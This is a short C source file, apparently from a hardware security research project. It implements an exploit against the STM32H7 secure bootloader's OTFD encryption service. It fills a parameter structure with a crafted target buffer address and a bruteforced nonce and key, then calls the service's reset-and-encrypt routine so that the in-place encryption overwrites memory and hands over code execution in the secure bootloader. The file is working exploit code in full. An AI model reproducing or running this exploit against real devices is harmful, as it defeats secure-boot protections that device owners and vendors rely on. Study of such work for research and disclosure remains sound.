/**
 * RSS OTFD exploit to gain code execution in the secure bootlodaer.
 * Created in 2025 by GaryOderNichts.
 */

#include "RSSfail.h"
#include "stm32h7xx_hal.h"
#include "RSS_OTFD.h"
#include <stdio.h>

#define OTFDEC1_REGION1_START_ADD                               0x90002000UL
#define OTFDREGION_ID                                           1U

RSS_OTFD_ENC_Params_t OtfdEncData;

void RSSFail_performEncrypt(void)
{
  // Storing the keys on stack should be fine, the RSS call will copy them immediately
  uint32_t nonce[2], key[4];

  // Data and size which will be encrypted in-place
  OtfdEncData.data.buffer = (uint8_t*) 0x20000800 - 0x30 - 0x4;
  OtfdEncData.data.size = 0x4;;
  // Ospi address
  OtfdEncData.data.dest = OTFDEC1_REGION1_START_ADD;
  // Otfd region information
  OtfdEncData.region.number = (uint32_t) (OTFDREGION_ID - 1);
  OtfdEncData.region.mode = (OTFDEC_REG_MODE_DATA_ACCESSES_ONLY >> 0x4UL);
  OtfdEncData.region.version = 0U;

  // Nonce and key found by bruteforcer for address 0x24004000
  nonce[0] = 0x43a44da3;
  nonce[1] = 0x92261edc;
  key[0] = 0xb95154df;
  key[1] = 0x05bf505f;
  key[2] = 0x08ef0476;
  key[3] = 0xb50ae336;
  OtfdEncData.region.nonce = nonce;
  OtfdEncData.region.key = key;

  printf("Resetting and encrypting\r\n");
  fflush(stdout);

  // Call the RSS code, note that this will reset the CPU
  RSS_OTFD->resetAndEncrypt(&OtfdEncData);
}
